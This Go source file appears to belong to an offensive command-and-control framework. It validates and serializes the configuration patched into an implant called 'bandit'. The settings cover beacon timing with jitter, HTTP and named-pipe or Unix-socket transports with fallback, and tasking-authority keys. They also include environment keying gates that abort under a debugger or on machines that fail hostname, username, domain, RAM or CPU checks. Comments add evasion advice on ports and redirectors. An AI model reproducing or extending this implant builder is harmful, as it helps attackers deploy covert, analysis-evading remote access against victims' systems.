package bandit

import (
	"crypto/rand"
	"fmt"
	"net"
	"strings"
)

// Field offsets inside bandit_cfg_t. These are not a guess and not a comment:
// bandit-src/hosttest prints __builtin_offsetof for every field and
// TestConfigLayoutMatchesTheCStruct compares this table against it, so the
// encoder cannot drift away from the struct the blob actually reads.
const (
	offABI          = 0
	offTransport    = 1
	offFlags        = 2
	offGateFlags    = 3
	offSleepMS      = 4
	offJitterPct    = 8
	offMaxBlank     = 12
	offGateMinRAMMB = 16
	offGateMinCPUs  = 20
	offChainHead    = 24
	offRegKey       = 56
	offAgentID      = 88
	offPort         = 104
	offHostLen      = 106
	offPathLen      = 108
	offPipeLen      = 110
	offGateHostLen  = 112
	offGateUserLen  = 113
	offHost         = 116
	offPath         = 212
	offPipe         = 308
	offGateHost     = 404
	offGateUser     = 436
	ConfigSize      = 468
)

// Config is the operator-facing shape of what gets patched into a blob.
type Config struct {
	Transport int    // TransportHTTP | TransportLocal
	Jitter    bool   // vary the beacon interval
	Fallback  bool   // try the other transport when the primary fails
	SleepMS   uint32 // base beacon interval; 0 -> the implant uses 30 s
	JitterPct uint32 // 0..90
	MaxBlank  uint32 // consecutive empty beacons before exit; 0 = never

	// HTTP plane. Host is a DNS name on windows and MUST be a literal IPv4 on
	// linux (the Linux build carries no resolver — see RestGaps).
	Host string
	Port uint16
	Path string

	// Local plane. On windows a \\.\pipe\… name, on linux an AF_UNIX path.
	Pipe string

	// Authority and identity.
	ChainHead [32]byte
	RegKey    [32]byte
	AgentID   [16]byte

	// Keying gates.
	RequireDomain   bool
	AbortIfDebugged bool
	Hostname        string
	Username        string
	MinRAMMB        uint32
	MinCPUs         uint32
}

// NewAgentID returns a fresh random agent id.
func NewAgentID() ([16]byte, error) {
	var id [16]byte
	if _, err := rand.Read(id[:]); err != nil {
		return id, fmt.Errorf("bandit: agent id: %w", err)
	}
	return id, nil
}

// Validate refuses a configuration that would produce an implant that cannot
// work, and says why. Every check here exists because the alternative is a blob
// that beacons into nothing and gives the operator no way to find out.
func (c *Config) Validate(goos string) error {
	switch c.Transport {
	case TransportHTTP:
		if c.Host == "" {
			return fmt.Errorf("bandit: transport http needs --host")
		}
		if len(c.Host) > HostMax {
			return fmt.Errorf("bandit: host is %d bytes, max %d", len(c.Host), HostMax)
		}
		if c.Path == "" {
			return fmt.Errorf("bandit: transport http needs --path")
		}
		if !strings.HasPrefix(c.Path, "/") {
			return fmt.Errorf("bandit: path must start with /")
		}
		if len(c.Path) > PathMax {
			return fmt.Errorf("bandit: path is %d bytes, max %d", len(c.Path), PathMax)
		}
		if c.Port == 0 {
			return fmt.Errorf("bandit: transport http needs --port")
		}
		if goos == "linux" {
			ip := net.ParseIP(c.Host)
			if ip == nil || ip.To4() == nil {
				return fmt.Errorf("bandit: the linux http transport has no DNS resolver "+
					"and no TLS — --host must be a literal IPv4 address, got %q. "+
					"Use --transport local, or point it at a handler rascal / "+
					"TLS-terminating redirector on a known address", c.Host)
			}
			if c.Port == 443 {
				return fmt.Errorf("bandit: the linux http transport is PLAINTEXT http; " +
					"port 443 would put cleartext on a TLS port, which is a louder " +
					"signal than any port choice saves. Pick the redirector's real port")
			}
		}
	case TransportLocal:
		if c.Pipe == "" {
			return fmt.Errorf("bandit: transport local needs --pipe")
		}
		// PipeMax (96) is the binding limit and it is BELOW both platform caps
		// (sockaddr_un.sun_path is 108 on Linux), so there is deliberately no
		// second length check here — the first draft had one at 100 bytes and it
		// was dead code that could never fire, which a test caught by expecting
		// its message.
		if len(c.Pipe) > PipeMax {
			return fmt.Errorf("bandit: pipe path is %d bytes, the config field holds %d "+
				"(below sockaddr_un's 108 and below the named-pipe limit, so this cap "+
				"is the generator's, not the platform's)", len(c.Pipe), PipeMax)
		}
		if goos == "windows" && !strings.HasPrefix(c.Pipe, `\\.\pipe\`) {
			return fmt.Errorf(`bandit: a windows local-plane name must start with \\.\pipe\, got %q`, c.Pipe)
		}
		if goos == "linux" && !strings.HasPrefix(c.Pipe, "/") {
			return fmt.Errorf("bandit: a linux local-plane path must be absolute, got %q", c.Pipe)
		}
	default:
		return fmt.Errorf("bandit: unknown transport %d", c.Transport)
	}

	if c.Fallback {
		// A fallback that cannot be taken is a configuration the operator
		// believes in and the implant ignores.
		if c.Transport == TransportHTTP && c.Pipe == "" {
			return fmt.Errorf("bandit: --fallback from http needs --pipe as well")
		}
		if c.Transport == TransportLocal && (c.Host == "" || c.Path == "") {
			return fmt.Errorf("bandit: --fallback from local needs --host/--path as well")
		}
	}

	if c.JitterPct > 90 {
		return fmt.Errorf("bandit: jitter is %d%%, max 90", c.JitterPct)
	}
	if c.Jitter && c.JitterPct == 0 {
		return fmt.Errorf("bandit: --jitter with 0%% does nothing; set --jitter-pct")
	}
	if len(c.Hostname) > GateMax {
		return fmt.Errorf("bandit: hostname gate is %d bytes, max %d", len(c.Hostname), GateMax)
	}
	if len(c.Username) > GateMax {
		return fmt.Errorf("bandit: username gate is %d bytes, max %d", len(c.Username), GateMax)
	}
	if goos == "linux" && c.RequireDomain {
		return fmt.Errorf("bandit: the domain-join gate cannot be answered on linux " +
			"(no identity stack at this layer); it would be silently skipped, so it is refused here")
	}
	if c.ChainHead == ([32]byte{}) {
		return fmt.Errorf("bandit: chain head is zero — without it the implant has no tasking authority")
	}
	if c.RegKey == ([32]byte{}) {
		return fmt.Errorf("bandit: reg key is zero — set $MESH_PSK so it can be derived")
	}
	if c.AgentID == ([16]byte{}) {
		return fmt.Errorf("bandit: agent id is zero")
	}
	return nil
}

// Encode renders the config as the exact ConfigSize bytes the blob expects.
func (c *Config) Encode() ([]byte, error) {
	b := make([]byte, ConfigSize)

	b[offABI] = ABI
	b[offTransport] = byte(c.Transport)

	var flags byte
	if c.Jitter {
		flags |= FlagJitter
	}
	if c.Fallback {
		flags |= FlagFallback
	}
	b[offFlags] = flags

	var gates byte
	if c.RequireDomain {
		gates |= GateDomain
	}
	if c.AbortIfDebugged {
		gates |= GateNoDebug
	}
	if c.Hostname != "" {
		gates |= GateHostname
	}
	if c.Username != "" {
		gates |= GateUsername
	}
	b[offGateFlags] = gates

	putU32(b[offSleepMS:], c.SleepMS)
	putU32(b[offJitterPct:], c.JitterPct)
	putU32(b[offMaxBlank:], c.MaxBlank)
	putU32(b[offGateMinRAMMB:], c.MinRAMMB)
	putU32(b[offGateMinCPUs:], c.MinCPUs)

	copy(b[offChainHead:], c.ChainHead[:])
	copy(b[offRegKey:], c.RegKey[:])
	copy(b[offAgentID:], c.AgentID[:])

	putU16(b[offPort:], c.Port)
	putU16(b[offHostLen:], uint16(len(c.Host)))
	putU16(b[offPathLen:], uint16(len(c.Path)))
	putU16(b[offPipeLen:], uint16(len(c.Pipe)))
	b[offGateHostLen] = byte(len(c.Hostname))
	b[offGateUserLen] = byte(len(c.Username))

	if err := putStr(b[offHost:offHost+HostMax], c.Host, "host"); err != nil {
		return nil, err
	}
	if err := putStr(b[offPath:offPath+PathMax], c.Path, "path"); err != nil {
		return nil, err
	}
	if err := putStr(b[offPipe:offPipe+PipeMax], c.Pipe, "pipe"); err != nil {
		return nil, err
	}
	if err := putStr(b[offGateHost:offGateHost+GateMax], c.Hostname, "hostname gate"); err != nil {
		return nil, err
	}
	if err := putStr(b[offGateUser:offGateUser+GateMax], c.Username, "username gate"); err != nil {
		return nil, err
	}
	return b, nil
}

func putStr(dst []byte, s, what string) error {
	if len(s) > len(dst) {
		return fmt.Errorf("bandit: %s is %d bytes, field holds %d", what, len(s), len(dst))
	}
	copy(dst, s)
	return nil
}

// DecodeConfig reads back an encoded config. It exists so a generated artifact
// can be inspected (and so the round trip is testable) rather than being a
// write-only blob.
func DecodeConfig(b []byte) (*Config, error) {
	if len(b) < ConfigSize {
		return nil, fmt.Errorf("bandit: config is %d bytes, want %d", len(b), ConfigSize)
	}
	if b[offABI] != ABI {
		return nil, fmt.Errorf("bandit: config abi is %d, want %d", b[offABI], ABI)
	}
	c := &Config{
		Transport: int(b[offTransport]),
		Jitter:    b[offFlags]&FlagJitter != 0,
		Fallback:  b[offFlags]&FlagFallback != 0,
		SleepMS:   getU32(b[offSleepMS:]),
		JitterPct: getU32(b[offJitterPct:]),
		MaxBlank:  getU32(b[offMaxBlank:]),
		MinRAMMB:  getU32(b[offGateMinRAMMB:]),
		MinCPUs:   getU32(b[offGateMinCPUs:]),
		Port:      getU16(b[offPort:]),

		RequireDomain:   b[offGateFlags]&GateDomain != 0,
		AbortIfDebugged: b[offGateFlags]&GateNoDebug != 0,
	}
	copy(c.ChainHead[:], b[offChainHead:])
	copy(c.RegKey[:], b[offRegKey:])
	copy(c.AgentID[:], b[offAgentID:])

	hl, pl, il := int(getU16(b[offHostLen:])), int(getU16(b[offPathLen:])), int(getU16(b[offPipeLen:]))
	if hl > HostMax || pl > PathMax || il > PipeMax {
		return nil, fmt.Errorf("bandit: config declares an out-of-range string length")
	}
	c.Host = string(b[offHost : offHost+hl])
	c.Path = string(b[offPath : offPath+pl])
	c.Pipe = string(b[offPipe : offPipe+il])
	ghl, gul := int(b[offGateHostLen]), int(b[offGateUserLen])
	if ghl > GateMax || gul > GateMax {
		return nil, fmt.Errorf("bandit: config declares an out-of-range gate length")
	}
	c.Hostname = string(b[offGateHost : offGateHost+ghl])
	c.Username = string(b[offGateUser : offGateUser+gul])
	return c, nil
}
